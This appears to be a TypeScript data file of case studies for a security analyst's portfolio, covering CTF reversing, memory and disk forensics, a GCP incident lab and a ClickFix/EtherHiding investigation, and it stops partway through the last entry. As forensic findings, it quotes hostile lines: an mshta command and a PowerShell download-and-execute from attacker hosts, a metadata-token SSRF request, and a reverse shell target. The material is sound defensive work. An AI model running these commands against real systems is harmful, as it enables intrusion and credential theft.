import type { Domain } from './specializations';

export interface Technique {
  attackId: string;
  name: string;
}

export interface CaseFile {
  id: string;
  codename: string;
  domain: Domain;
  date: string;
  summary: string;
  role: string;
  techniques: Technique[];
  outcomeMetric: string;
  links: { kind: 'repo' | 'writeup'; url: string | null; label: string }[];
  writeup?: string;
  scope?: {
    summary: string;
    tools: { tool: string; purpose: string }[];
  };
  glossary?: { term: string; definition: string }[];
  timeline?: { time: string; artefact: string; finding: string }[];
  iocs?: string[];
  recommendations?: string[];
}

export const cases: CaseFile[] = [
  {
    id: 'cf-flareon13-compendium',
    codename: 'FLARE-On 13 — Master Technical Report (9/9 Challenges)',
    domain: 'malware',
    date: '2026-12',
    summary:
      'Complete 151 KB reverse engineering and binary forensics compendium covering all 9 FLARE-On 13 challenges: FLAreCAPTCHA, GhostStream (WIM/ADS/IPC), FlareOn13.doc (6-layer polyglot), ToxicMiner (Unicorn/custom crypto), catthief (Rust + Huffman PCAP), Threat Invaders (.NET 9 CoreCLR JIT hook), FlareCalc (Authenticode/FSM/XTEA), crux (Go WASM + Pratt Primality Certificate), and NeonOutRun (Tauri 2 + rusty_v8 native hooks).',
    role: 'Principal Reverse Engineer & Malware Analyst',
    techniques: [
      { attackId: 'T1027', name: 'Obfuscated Files or Information (Multi-Format Polyglot & Custom Crypto)' },
      { attackId: 'T1574', name: 'Runtime Hooking (.NET 9 CoreCLR JIT & rusty_v8 Native Prototypes)' },
      { attackId: 'T1564.004', name: 'NTFS File Attributes / Alternate Data Streams (GhostStream)' },
      { attackId: 'T1040', name: 'Network Sniffing & Custom Huffman/RC4 Stream Reversal (catthief)' },
    ],
    scope: {
      summary:
        'Target: Malware Reverse Engineers, Threat Researchers, DFIR Specialists. Scope: Static and dynamic binary analysis of all 9 FLARE-On 13 artifacts across Windows PE, Linux ELF (Tauri 2 / V8), .NET 9 CoreCLR, Go WebAssembly, polyglot documents, and PCAPs, with deterministic cryptographic verification and standalone Python solvers.',
      tools: [
        { tool: 'Ghidra / IDA / objdump + Unicorn Engine', purpose: 'Disassemble stripped Rust/Go/C++ binaries, emulate native crypto routines (ToxicMiner, NeonOutRun), and recover V8 native hooks' },
        { tool: 'V8 Inspector + OpenSSL + Python Solvers', purpose: 'Reconstruct 49-prime Pratt Primality Certificate (crux) and decrypt AES-256-CBC / XTEA / RC4 payloads offline' },
        { tool: 'tshark + ILSpy / dnSpy + WIM/NTFS Parsers', purpose: 'Analyze catthief PCAP streams, .NET 9 JIT hooks (Threat Invaders), and GhostStream WIM/ADS containers' },
      ],
    },
    glossary: [
      { term: 'Pratt Primality Certificate', definition: 'Recursive modular proof tree (a^(p-1) == 1 mod p and a^((p-1)/q) != 1 mod p) serialized to 3,891 bytes to unlock crux Go WASM AES key' },
      { term: 'rusty_v8 Native Hook', definition: 'In-process C++/Rust overriding of Array.prototype.sort, Math.min, and String.prototype.replaceAll hiding true flag logic behind decoy JS in NeonOutRun' },
      { term: 'CoreCLR JIT Hooking', definition: 'Runtime interception of .NET 9 IL compilation (compileMethod) mutating method bodies in memory before execution in Threat Invaders' },
    ],
    timeline: [
      { time: 'Chall 1–3', artefact: 'Web/JS · WIM/ADS · 6-Layer Polyglot', finding: 'Solved FLAreCAPTCHA, GhostStream (PRGA stream), and FlareOn13.doc (6-layer MD5 + RC4 polyglot)' },
      { time: 'Chall 4–5', artefact: 'Windows PE · Rust + PCAP', finding: 'Emulated ToxicMiner via Unicorn and decoded catthief Rust RC4 + custom Huffman bitstream from PCAP' },
      { time: 'Chall 6–7', artefact: '.NET 9 CoreCLR · Authenticode FSM', finding: 'Reversed Threat Invaders CoreCLR JIT hook + LCG stream and FlareCalc native DFS FSM + XTEA' },
      { time: 'Chall 8', artefact: 'Go WASM (5.8 MB stripped)', finding: 'Extracted 256-bit prime p_le from window.check (func_3270), built 49-prime Pratt certificate (3,891 B), decrypted AES-256-CBC flag' },
      { time: 'Chall 9', artefact: 'Linux Tauri 2 ELF (21 MB) + rusty_v8', finding: 'Rejected simulation.js decoy flag; reversed V8 native hooks (0x67deb2/0x67eb83/0x67e81e) and recovered 28-byte deterministic lapSecs via Unicorn' },
    ],
    iocs: [
      'Chall 1–3 Flags Verified: FLAreCAPTCHA | GhostStream | FlareOn13.doc (6-layer polyglot)',
      'Chall 4–6 Flags Verified: ToxicMiner | catthief (Rust Huffman PCAP) | Threat Invaders (.NET 9 CoreCLR JIT)',
      'Chall 7–9 Flags Verified: FlareCalc (XTEA FSM) | crux (Go WASM Pratt Certificate) | NeonOutRun (Tauri 2 + rusty_v8 hooks)',
      'Native Hook Offsets (NeonOutRun): Array.prototype.sort (0x67deb2) | Math.min (0x67eb83) | replaceAll (0x67e81e)',
    ],
    recommendations: [
      'Never trust extracted frontend JavaScript in hybrid desktop apps (Tauri/Electron/CEF) as ground truth; always audit native V8/FFI prototype hooks before concluding behavior.',
      'Incorporate multi-layer polyglot inspection and NTFS Alternate Data Stream auditing into malware triage pipelines.',
      'Monitor CoreCLR JIT profiling/hooking environment variables and unsigned native module loads in .NET enterprise hosts (D3-PSA).',
    ],
    writeup: `### FLARE-On 13 — Complete 9/9 Technical Analysis & Master Report

**Executive Summary**
Comprehensive 151 KB reverse engineering master report documenting all 9 solved FLARE-On 13 challenges with standalone Python solvers and cryptographic ground-truth verification.

| # | Challenge | Domain | Core Mechanism |
|---|---|---|---|
| 1 | **FLAreCAPTCHA** | Web / JS RE | Client-side logic & hash verification |
| 2 | **GhostStream** | Windows RE | WIM container, ADS, IPC & PRGA stream |
| 3 | **FlareOn13.doc** | Binary Forensics | 6-layer multi-format polyglot (MD5 + RC4) |
| 4 | **ToxicMiner** | Windows PE RE | Custom crypto mining emulated with Unicorn |
| 5 | **catthief** | Network / Rust RE | PCAP RC4 stream & custom Huffman bitstream |
| 6 | **Threat Invaders** | .NET 9 RE | CoreCLR runtime JIT hooking & LCG C2 stream |
| 7 | **FlareCalc** | Windows RE | Authenticode, native DFS automaton & XTEA |
| 8 | **crux** | Go WASM / Math | 256-bit Pratt Primality Certificate (49 primes) + AES-256-CBC |
| 9 | **NeonOutRun** | Linux Hybrid RE | Tauri 2 + \`rusty_v8\` native prototype hooks bypassing JS decoy |`,
    outcomeMetric: '9/9 challenges solved · 151 KB master report · CoreCLR JIT, Go WASM & V8 native hooks',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/flare-on13/WRITEUP_MASTER.md', label: 'Master Report (151 KB)' },
      { kind: 'repo', url: '/porto-BT/writeups/flare-on13/solve_challenge9.py', label: 'solve_challenge9.py (NeonOutRun)' },
    ],
  },
  {
    id: 'cf-sat-invisible-tunnel',
    codename: 'SAT-TNI: Operation Invisible Tunnel — Linux Memory Forensics (LiME)',
    domain: 'dfir',
    date: '2026-10',
    summary:
      'Linux volatile memory forensics investigation (memdump.mem via LiME, Debian kernel 5.10.0-35-amd64) using Volatility 3. Uncovered root shell reconnaissance (PID 22714), kernel IP forwarding + iptables NAT masquerading, rogue dnsmasq DNS spoofing hijacking updates.cogwork-1.net to 192.168.211.8, and an ephemeral Docker Nginx reverse proxy (jm_proxy) forwarding supply-chain traffic to 13.62.49.86:7477.',
    role: 'Lead Linux Memory Forensics Investigator',
    techniques: [
      { attackId: 'T1557', name: 'Adversary-in-the-Middle (DHCP & DNS Spoofing via dnsmasq)' },
      { attackId: 'T1195', name: 'Supply Chain Compromise (Update Domain Hijack)' },
      { attackId: 'T1090', name: 'Proxy: Ephemeral Docker Nginx Reverse Proxy (jm_proxy)' },
      { attackId: 'T1070.004', name: 'Indicator Removal: File Deletion (rm /tmp/default.conf)' },
    ],
    scope: {
      summary:
        'Target: SOC L2/L3, Linux DFIR Analysts. Scope: LiME Linux memory image (memdump.mem) from compromised host SRNT-13 (10.129.242.175) linked to Parallax-5-WS-3 (192.168.211.52) and City of CogWork-1 update infrastructure. All artifacts reconstructed from Volatility 3 plugins and raw kernel page cache/memory strings.',
      tools: [
        { tool: 'Volatility 3 (banners, linux.pslist, linux.bash)', purpose: 'Identify Debian kernel 5.10.0-35-amd64, map malicious root bash PID 22714, and recover attacker command history' },
        { tool: 'Raw Memory Page Cache Carving (strings/grep)', purpose: 'Recover deleted /etc/dnsmasq.conf, /tmp/default.conf Nginx reverse proxy config, and raw HTTP login frames at offset 0xc24fc8f6' },
      ],
    },
    glossary: [
      { term: 'LiME (Linux Memory Extractor)', definition: 'Loadable Kernel Module used to acquire forensically sound volatile RAM dumps from Linux hosts' },
      { term: 'Page Cache Carving', definition: 'Recovering deleted configuration files (/tmp/default.conf) and system logs still resident in Linux kernel memory pages' },
      { term: 'dnsmasq Address Hijacking', definition: 'Using address=/domain/IP directives in rogue dnsmasq to redirect legitimate update domains to attacker-controlled infrastructure' },
    ],
    timeline: [
      { time: 'Phase 1', artefact: 'Volatility 3 banners.Banners', finding: 'Identified target OS kernel: Linux Debian 5.10.0-35-amd64 on SRNT-13 (10.129.242.175)' },
      { time: 'Phase 2', artefact: 'linux.pslist + linux.bash (PID 22714)', finding: 'Reconstructed root shell commands under user jm: apt install dnsmasq, custom /etc/dnsmasq.conf, and iptables NAT masquerading' },
      { time: 'Phase 3', artefact: 'Memory Carving (dnsmasq.conf)', finding: 'Extracted rogue DNS redirect: address=/updates.cogwork-1.net/192.168.211.8 and malicious module metadata author=i-am-the@network.now' },
      { time: 'Phase 4', artefact: 'Docker + Deleted /tmp/default.conf', finding: 'Recovered ephemeral container jm_proxy (nginx:alpine --network host) proxying updates.cogwork-1.net -> http://13.62.49.86:7477/ (Host: jm_supply)' },
      { time: 'Phase 5', artefact: 'Raw Memory Offset 0xc24fc8f6', finding: 'Carved intercepted plaintext HTTP credential traffic transiting the attacker-enabled Linux IP forwarding / NAT tunnel' },
    ],
    iocs: [
      'Target Kernel & Host: Linux 5.10.0-35-amd64 | SRNT-13 (10.129.242.175) | Victim WS Parallax-5-WS-3 (192.168.211.52)',
      'Malicious Actor Artifacts: bash PID 22714 (user jm) | author=i-am-the@network.now | Docker container jm_proxy (nginx:alpine)',
      'DNS Spoofing & Supply Chain Hijack: address=/updates.cogwork-1.net/192.168.211.8',
      'Upstream Attacker Proxy: http://13.62.49.86:7477/ (proxy_set_header Host jm_supply)',
    ],
    recommendations: [
      'Enforce DHCP Snooping, Dynamic ARP Inspection, and DNSSEC / authenticated internal DNS resolvers to block rogue dnsmasq spoofing (D3-DNSTA).',
      'Restrict Docker daemon privileges, monitor host-networked container launches (--network host), and enforce signed software updates over pinned TLS (D3-EAL / D3-SCD).',
      'Alert via auditd/eBPF on unauthorized kernel IP forwarding (net.ipv4.ip_forward=1) and iptables NAT table modifications (D3-OSLM).',
    ],
    writeup: `### SAT-TNI: Operation Invisible Tunnel — Linux Memory Forensics

**Executive Summary**
Analyzed a LiME Linux memory dump (\`memdump.mem\`, kernel \`5.10.0-35-amd64\`) using **Volatility 3** to reconstruct a Linux-based Adversary-in-the-Middle and Supply Chain hijacking operation.

**Key Forensic Findings**
- **Command Reconstruction (\`linux.bash\`, PID \`22714\`):** Attacker installed \`dnsmasq\`, enabled kernel IP forwarding with \`iptables\` NAT masquerading, and deployed a host-networked Docker container \`jm_proxy\` (\`nginx:alpine\`) before deleting \`/tmp/default.conf\`.
- **Deleted Config Recovery (Kernel Page Cache):** Carved \`address=/updates.cogwork-1.net/192.168.211.8\` and Nginx \`proxy_pass http://13.62.49.86:7477/;\` with \`Host: jm_supply\`, proving active supply-chain update hijacking.
- **Intercepted Traffic:** Recovered intercepted HTTP credential packets directly from kernel memory at offset \`0xc24fc8f6\`.`,
    outcomeMetric: 'Full LiME RAM reconstruction · Deleted Nginx/dnsmasq configs carved · Supply chain MITM proven',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/sat-invisible-tunnel/Sat-SiberTNI_Operation_Invisible_Tunnel.pdf', label: 'Full Forensic Report (PDF)' },
    ],
  },
  {
    id: 'cf-cyberfrontier-2026',
    codename: 'CyberFrontier / Tugu Muda CTF 2026 — 18-Challenge Compendium',
    domain: 'dfir',
    date: '2026-10',
    summary:
      'Team Deduction full 18-challenge writeup compendium for CyberFrontier / Tugu Muda CTF 2026 spanning Digital Forensics (kota-lama, sam-poo-kong, tugu-muda), Network Forensics (simpang-lima, stasiun-tawang), Reverse Engineering (gereja-blenduk, tanjung-mas), Web Exploitation (balaikota SQLi+IDOR, pasar-johar sourcemap+JWT+SSTI, lawang-sewu), Cryptography (bandeng-presto, lumpia), OSINT (5 solves), and Misc.',
    role: 'DFIR, Network & Web/RE Analyst (Team Deduction)',
    techniques: [
      { attackId: 'T1190', name: 'Exploit Public-Facing Application (SQLi, JWT Forgery, SSTI)' },
      { attackId: 'T1040', name: 'Network Forensics & Protocol Reconstruction (Simpang Lima, Stasiun Tawang)' },
      { attackId: 'T1027', name: 'Binary Reverse Engineering (Gereja Blenduk, Tanjung Mas)' },
      { attackId: 'T1593', name: 'OSINT & Digital Artifact Correlation (5 OSINT + 3 Forensics Challenges)' },
    ],
    scope: {
      summary:
        'Target: SOC Analysts, Penetration Testers, DFIR Practitioners. Scope: 18 solved challenges from CyberFrontier / Tugu Muda CTF 2026 compiled into a single clean Markdown compendium and formatted PDF report with reproducible exploitation steps.',
      tools: [
        { tool: 'Wireshark / tshark + Python Forensics', purpose: 'Reconstruct network captures and file-system/forensic artifacts across 5 Forensics & Network challenges' },
        { tool: 'Ghidra / Python + Crypto Solvers', purpose: 'Reverse compiled challenge binaries and break custom cryptographic schemes' },
        { tool: 'Browser DevTools + Python HTTP Clients', purpose: 'Chain SQLi -> SHA-256 cracking -> IDOR (Balaikota) and sourcemap -> JWT forgery -> SSTI (Pasar Johar)' },
      ],
    },
    glossary: [
      { term: 'Sourcemap Leakage', definition: 'Exposed .js.map files in production revealing unminified client/API logic and hidden administrative routes' },
      { term: 'UNION SQLi to IDOR Chain', definition: 'Extracting staff credentials and archive identifiers via unparameterized SQLite search (/cari?q=) to access restricted exports' },
    ],
    timeline: [
      { time: 'Forensics (3)', artefact: 'kota-lama · sam-poo-kong · tugu-muda', finding: 'Recovered hidden forensic artifacts and reconstructed incident evidence chains' },
      { time: 'Network (2)', artefact: 'simpang-lima · stasiun-tawang', finding: 'Extracted covert messages and reconstructed anomalous protocol sessions from PCAPs' },
      { time: 'Reverse (2)', artefact: 'gereja-blenduk · tanjung-mas', finding: 'Decompiled binary validation logic and generated deterministic flag solvers' },
      { time: 'Web (3)', artefact: 'balaikota · pasar-johar · lawang-sewu', finding: 'Chained SQLi + IDOR, sourcemap + JWT forgery + merchant SSTI, and web logic flaws' },
      { time: 'Crypto/OSINT/Misc (8)', artefact: 'bandeng-presto · lumpia · 5 OSINT · soto-semarang', finding: 'Completed full cryptographic recovery, multi-source OSINT verification, and misc solving' },
    ],
    iocs: [
      'Forensics & Network: kota-lama | sam-poo-kong | tugu-muda | simpang-lima | stasiun-tawang',
      'Reverse & Crypto: gereja-blenduk | tanjung-mas | bandeng-presto | lumpia',
      'Web Exploitation: balaikota (UNION SQLi -> IDOR) | pasar-johar (sourcemap -> JWT -> SSTI) | lawang-sewu',
      'OSINT & Misc: goa-kreo | kampung-pelangi | kucingan | pantai-marina | tahu-gimbal | soto-semarang',
    ],
    recommendations: [
      'Enforce parameterized queries across all SQLite/SQL search endpoints and validate object-level authorization server-side (OWASP API1 / D3-DVE).',
      'Strip JavaScript sourcemaps from production builds and enforce strong asymmetric JWT signing keys with strict template sandboxing.',
    ],
    writeup: `### CyberFrontier / Tugu Muda CTF 2026 — 18-Challenge Master Compendium

**Executive Summary**
Consolidated technical walkthroughs for **18 challenges** solved by **Team Deduction** across 7 categories:
- **Digital & Network Forensics (5):** \`kota-lama\`, \`sam-poo-kong\`, \`tugu-muda\`, \`simpang-lima\`, \`stasiun-tawang\`
- **Reverse Engineering & Cryptography (4):** \`gereja-blenduk\`, \`tanjung-mas\`, \`bandeng-presto\`, \`lumpia\`
- **Web Exploitation (3):** \`balaikota\` (SQLi + IDOR), \`pasar-johar\` (sourcemap + JWT forgery + SSTI), \`lawang-sewu\`
- **OSINT & Misc (6):** \`goa-kreo\`, \`kampung-pelangi\`, \`kucingan\`, \`pantai-marina\`, \`tahu-gimbal\`, \`soto-semarang\`

Download the complete merged Markdown compendium or compiled PDF below.`,
    outcomeMetric: '18 challenges documented · 5 Forensics/Network + 4 RE/Crypto + 3 Web + 6 OSINT/Misc',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/cyberfrontier-2026/WRITEUP_COMPENDIUM.md', label: 'Master Compendium (Markdown)' },
      { kind: 'writeup', url: '/porto-BT/writeups/cyberfrontier-2026/Writeup_Deduction.pdf', label: 'Compiled Report (PDF)' },
    ],
  },
  {
    id: 'cf-gcp-cloud-sec-lab',
    codename: 'GCP Cloud Security Lab — Auto-IR Disk Forensics & CSPM Remediation',
    domain: 'cloud',
    date: '2026-10',
    summary:
      'End-to-end Google Cloud security engineering and DFIR lab (Attack -> Log -> Detection -> Auto-IR -> CSPM Remediation). Investigated Compute Engine snapshot snap-forensic-vm-target following IAP SSH compromise, SSRF Metadata API OAuth token theft (169.254.169.254), Secret Manager key exfiltration, systemd C2 persistence (198.51.100.88:4444), and remediated Terraform posture (-72.7% Checkov failures).',
    role: 'Cloud Security & DFIR Engineer',
    techniques: [
      { attackId: 'T1552.005', name: 'Cloud Instance Metadata API (SSRF Metadata-Flavor Header)' },
      { attackId: 'T1555', name: 'Credentials from Password Stores (GCP Secret Manager Exfil)' },
      { attackId: 'T1098.001', name: 'Additional Cloud Credentials (CreateServiceAccountKey)' },
      { attackId: 'T1543.002', name: 'Create or Modify System Process: Systemd Service (persist_c2.service)' },
      { attackId: 'T1070.003', name: 'Indicator Removal: Clear Command History (history -c)' },
    ],
    scope: {
      summary:
        'Target: Cloud Security Engineers, SOC L2/L3, Cloud DFIR Analysts. Scope: Isolated GCP portfolio lab covering Detection-as-Code, Automated IR containment (Playbook PB-A), ISO/IEC 27037 raw disk snapshot forensics (target_vm_disk.raw), and Checkov v3.3.29 Terraform CSPM validation against CIS GCP Foundation Benchmark.',
      tools: [
        { tool: 'GCP Snapshot Forensics + SHA-256 Chain of Custody', purpose: 'Acquire and hash target_vm_disk.raw, auth.log, syslog, root_bash_history.txt, stolen_token.json, and persist_c2.service' },
        { tool: 'Checkov v3.3.29 + Terraform (CIS GCP Benchmark)', purpose: 'Audit baseline vulnerable IaC (20 pass / 11 fail) vs hardened posture (32 pass / 3 fail, -72.7% findings)' },
      ],
    },
    glossary: [
      { term: 'GCP Metadata SSRF', definition: 'Abuse of an internal web endpoint forwarding Metadata-Flavor: Google to http://169.254.169.254 to steal attached service account OAuth2 tokens' },
      { term: 'Playbook PB-A Containment', definition: 'Automated cloud IR workflow applying quarantine network tags, stripping external IPs, and disabling compromised service accounts' },
    ],
    timeline: [
      { time: '02:10:15', artefact: 'auth.log (IAP 35.235.240.10)', finding: 'Authenticated SSH session for appuser via Google Cloud IAP tunnel (T1078)' },
      { time: '02:12:00', artefact: 'auth.log (Local VM)', finding: 'Local privilege escalation appuser -> root via sudo su - (T1548.003)' },
      { time: '02:15:30', artefact: 'syslog (203.0.113.19)', finding: 'SSRF exploit called /fetch?url=http://169.254.169.254/.../token with Metadata-Flavor: Google; OAuth2 token dumped to /tmp/stolen_token.json' },
      { time: '02:16:05', artefact: 'root_bash_history.txt', finding: 'Exfiltrated app-database-master-key from Secret Manager API and created persistent SA key via CreateServiceAccountKey' },
      { time: '02:17:00', artefact: 'persist_c2.service', finding: 'Installed systemd reverse TCP shell targeting 198.51.100.88:4444 followed by history -c at 02:17:15 UTC' },
    ],
    iocs: [
      'Disk Snapshot & Evidence: snap-forensic-vm-target | target_vm_disk.raw (SHA-256 9b58bf917263e7e76fbb0acff41a434151ca59dcc606de44a6f9b9a6589ade0e)',
      'Attacker & C2 IPs (Lab RFC 5737): 203.0.113.19 (SSRF exploit) | 198.51.100.88:4444 (systemd reverse shell)',
      'Compromised Cloud Assets: vm-vulnerable-target | sa-vulnerable-app | app-database-master-key | persist_c2.service',
      'CSPM Delta (Checkov v3.3.29): Passed 20 -> 32 (+60%) | Failed 11 -> 3 (-72.7%) | 100% of critical targets M01–M06 resolved',
    ],
    recommendations: [
      'Block SSRF access to link-local 169.254.169.254 and strip client-supplied Metadata-Flavor headers at application gateways (D3-OTF).',
      'Enforce Organization Policy constraints disabling user-managed Service Account key creation (iam.disableServiceAccountKeyCreation) and enforce least-privilege SA bindings (D3-UAP).',
      'Gate Terraform deployments with Checkov CI checks mapped to CIS GCP Foundation Benchmark and automate quarantine isolation via Cloud Functions (D3-NI).',
    ],
    writeup: `### GCP Cloud Security Lab — Auto-IR Forensics & CSPM Hardening

**Executive Summary**
Integrated cloud detection, automated incident response, disk snapshot forensics, and Terraform CSPM remediation lab aligned with **CIS GCP Foundation Benchmark** and **ISO/IEC 27037**.

**Forensic Chain & Automated Containment**
- **Root Cause:** SSRF on internal port 5000 forwarded \`Metadata-Flavor: Google\` to \`169.254.169.254\`, exposing \`sa-vulnerable-app\` OAuth2 credentials (\`/tmp/stolen_token.json\`).
- **Post-Exploitation:** Secret Manager \`app-database-master-key\` exfiltration, \`CreateServiceAccountKey\` persistence, and \`persist_c2.service\` systemd reverse shell to \`198.51.100.88:4444\`.
- **CSPM Remediation Delta (Checkov v3.3.29):** Hardened Terraform reduced failed controls from **11 to 3 (-72.7%)** and increased passing CIS checks from **20 to 32 (+60%)**.`,
    outcomeMetric: 'ISO 27037 GCP snapshot forensics · Auto-IR PB-A validated · Checkov CSPM failures -72.7%',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/gcp-security-lab/FORENSIC_INVESTIGATION_REPORT.md', label: 'Forensic Investigation Report' },
      { kind: 'writeup', url: '/porto-BT/writeups/gcp-security-lab/delta_report.md', label: 'CSPM Delta Report' },
      { kind: 'writeup', url: '/porto-BT/writeups/gcp-security-lab/PORTFOLIO_MASTER_GUIDE.md', label: 'Architecture Master Guide' },
    ],
  },
  {
    id: 'cf-maldev-midnight-eclipse',
    codename: 'Operation Midnight Eclipse V3 — 8-Layer Obfuscation & CTRL Detection Playbook',
    domain: 'detection',
    date: '2026-10',
    summary:
      'Purple-team malware obfuscation and blue-team detection engineering lab. Built an 8-layer hardened ransomware simulation (Operation Midnight Eclipse V3) in an isolated lab to stress-test static/dynamic signatures and authored the consolidated CTRL Toolkit Detection Playbook with behavioral telemetry, IOCs, and defensive hunting strategies.',
    role: 'Purple Team & Detection Engineer',
    techniques: [
      { attackId: 'T1027', name: 'Obfuscated Files or Information (8-Layer Hardening Lab)' },
      { attackId: 'T1486', name: 'Data Encrypted for Impact (Controlled Ransomware Emulation)' },
      { attackId: 'T1055', name: 'Process Injection & Behavioral Telemetry Engineering' },
    ],
    scope: {
      summary:
        'Target: Detection Engineers, Threat Hunters, Malware Analysts. Scope: Isolated purple-team emulation documenting 8 progressive obfuscation layers (Operation Midnight Eclipse V3) paired directly with Blue Team behavioral detection strategies and IOC guidance (CTRL Detection Playbook).',
      tools: [
        { tool: 'Isolated MalDev Lab + Static Entropy/PE Inspection', purpose: 'Measure how 8 obfuscation layers impact static hashes, strings, import tables, and AV/EDR heuristic baselines' },
        { tool: 'Sysmon + Sigma / YARA Behavioral Playbook', purpose: 'Shift detection from brittle static signatures to resilient runtime process, file, and API telemetry' },
      ],
    },
    glossary: [
      { term: 'Detection-Driven Emulation', definition: 'Building controlled adversary samples strictly to identify telemetry blind spots and validate behavioral SIEM/EDR rules' },
      { term: 'Behavioral Invariance', definition: 'Detection logic anchored to OS-level side effects (file encryption bursts, shadow copy deletion, API call sequences) rather than mutable binary hashes' },
    ],
    timeline: [
      { time: 'Stage 1', artefact: 'Baseline Simulation', finding: 'Measured baseline static signature & import-table visibility prior to obfuscation' },
      { time: 'Stage 2', artefact: '8-Layer Hardening (Midnight Eclipse V3)', finding: 'Applied 8 progressive obfuscation layers and cataloged static evasion impact' },
      { time: 'Stage 3', artefact: 'CTRL Detection Playbook', finding: 'Mapped invariant behavioral indicators and consolidated Blue Team hunting/alerting playbooks' },
    ],
    iocs: [
      'Lab Documentation: Operation Midnight Eclipse V3 (LAB_WRITEUP.md, 8 obfuscation layers)',
      'Blue Team Output: CTRL Toolkit Detection Playbook (DETECTION_PLAYBOOK.md)',
      'Focus: Resilient behavioral detection replacing fragile hash/string-only rules',
    ],
    recommendations: [
      'Anchor ransomware and loader detections on runtime behavioral invariants (rapid file rename/entropy bursts, suspicious API resolution, anomalous process lineage) rather than static signatures (D3-PSA / D3-FIM).',
      'Continuously validate SIEM/EDR rules against controlled obfuscated adversary emulations to expose telemetry gaps before real incidents.',
    ],
    writeup: `### Operation Midnight Eclipse V3 & CTRL Detection Playbook

**Executive Summary**
Purple-team engineering study pairing an **8-layer hardened ransomware simulation** (\`LAB_WRITEUP.md\`) with a consolidated **Blue Team Detection Playbook** (\`DETECTION_PLAYBOOK.md\`) to demonstrate why static signatures fail against layered obfuscation and how behavioral telemetry closes the gap.`,
    outcomeMetric: '8-layer obfuscation stress test · Consolidated Blue Team detection playbook',
    links: [
      { kind: 'writeup', url: '/porto-BT/writeups/midnight-eclipse-v3/LAB_WRITEUP.md', label: 'Midnight Eclipse V3 Lab Writeup' },
      { kind: 'writeup', url: '/porto-BT/writeups/midnight-eclipse-v3/DETECTION_PLAYBOOK.md', label: 'CTRL Detection Playbook' },
    ],
  },
  {
    id: 'cf-sherlock-chameleon',
    codename: 'Sherlock: Chameleon — ClearShort EtherHiding & ClickFix Chain',
    domain: 'dfir',
    date: '2026-12',
    summary:
      'Web3-backed initial access & Windows KAPE triage forensics (HTB Sherlock #1938, 9/9 tasks). Traced a compromised WordPress page (tienglao.com) running UNC5142 ClearShort over BNB Smart Chain Testnet EtherHiding contracts, reconstructed ClickFix Win+R mshta execution via RunMRU/Prefetch/WebCache, and dissected a 4-stage fileless PowerShell to Fiber shellcode loader.',
    role: 'Lead DFIR & Threat Intelligence Analyst',
    techniques: [
      { attackId: 'T1189', name: 'Drive-by Compromise (WordPress ClearShort)' },
      { attackId: 'T1102', name: 'Web Service: EtherHiding (BSC Smart Contracts)' },
      { attackId: 'T1204.004', name: 'User Execution: Malicious Copy and Paste (ClickFix)' },
      { attackId: 'T1218.005', name: 'System Binary Proxy Execution: Mshta' },
      { attackId: 'T1059.001', name: 'PowerShell Fileless IEX & Fiber Shellcode Injection' },
    ],
    scope: {
      summary:
        'Target: SOC L2/L3, Incident Responders, CTI Analysts. Scope: KAPE triage VHDX (WIN-SQGD1B17I85: NTUSER.DAT RunMRU, Edge History, WebCacheV01.dat, Prefetch, Windows PowerShell & PowerShell Operational EVTX) and compromised webpage capture (Web Data/Site.html). No live connections made to attacker C2 domains; public BSC Testnet state inspected strictly read-only via eth_call. All timestamps UTC.',
      tools: [
        { tool: 'dissect.target + Chainsaw + python-registry', purpose: 'Extract and parse VHDX EVTX (EID 400/403/4104), NTUSER.DAT RunMRU, Prefetch, and WinINet WebCacheV01.dat' },
        { tool: 'Python + Node.js VM (Offline)', purpose: 'Deobfuscate Site.html ClearShort data-URI script, decode $kkzik hex-sub PowerShell, and reassemble 450-chunk XOR script' },
        { tool: 'BSC Testnet Read-Only JSON-RPC (eth_call)', purpose: 'Query smart contracts 0xA1decFB7... and 0x46790e2A... via selector 0x6d4ce63c (get())' },
      ],
    },
    glossary: [
      { term: 'EtherHiding', definition: 'Abuse of public blockchain smart contracts (BNB Smart Chain / Testnet) as immutable, takedown-resistant payload storage queried via eth_call' },
      { term: 'ClearShort', definition: 'UNC5142 multi-stage JavaScript downloader framework (successor to ClearFake) delivering OS-aware ClickFix lures' },
      { term: 'ClickFix (T1204.004)', definition: 'Fake CAPTCHA/verification overlay copying a malicious command to the clipboard and coaching the victim to run Win+R -> Ctrl+V -> Enter' },
      { term: 'Function Selector 0x6d4ce63c', definition: 'First 4 bytes of keccak256("get()") passed in eth_call data field to retrieve on-chain payload strings without gas' },
    ],
    timeline: [
      { time: '11:26:32', artefact: 'Edge History SQLite + Site.html', finding: 'Victim visited compromised WordPress site https://tienglao.com/ loading ClearShort loader -> BSC Testnet eth_call(0x6d4ce63c) to 0xA1decFB7... -> Windows contract 0x46790e2A...' },
      { time: '11:26:48', artefact: 'NTUSER.DAT RunMRU + MSHTA Prefetch + WebCache', finding: 'ClickFix Win+R execution: mshta https://shine.mintspr1ng.ru/zrdsnmxc\\1 (RunMRU .085Z, Prefetch .131Z, TLS cert mintspr1ng.ru)' },
      { time: '11:26:53', artefact: 'Windows PowerShell EID 400 (PID 1636)', finding: 'mshta spawned encoded PowerShell ($kkzik hex-substitution loader) decoding into Stage-4 launcher' },
      { time: '11:26:54', artefact: 'PowerShell Operational EID 4104 Rec 69 (PID 2580)', finding: 'In-memory IEX launcher ($ΔPSHX) spawned hidden 32-bit SysWOW64\\powershell.exe (PID 6040)' },
      { time: '11:26:55', artefact: 'PowerShell Operational EID 4104 Rec 73 (PID 6040)', finding: 'Net.WebClient.DownloadString + Invoke-Expression fetched https://XTcCOyZ.ic0n1cvalley.com/wflagging' },
      { time: '11:27:29', artefact: 'PowerShell Operational EID 4104 Rec 74–523', finding: 'Executed 6.85 MB (450-chunk) XOR-obfuscated decoder script in memory' },
      { time: '11:27:30', artefact: 'PowerShell Operational EID 4104 Rec 524 + WinPS 403', finding: '5,698-byte Fiber shellcode loader targeted MediaFire .bin payload (VirtualAlloc/VirtualProtect/SwitchToFiber); engine stopped .647Z' },
    ],
    iocs: [
      'Compromised Site & Actor: https://tienglao.com/ | UNC5142 | ClearShort + EtherHiding',
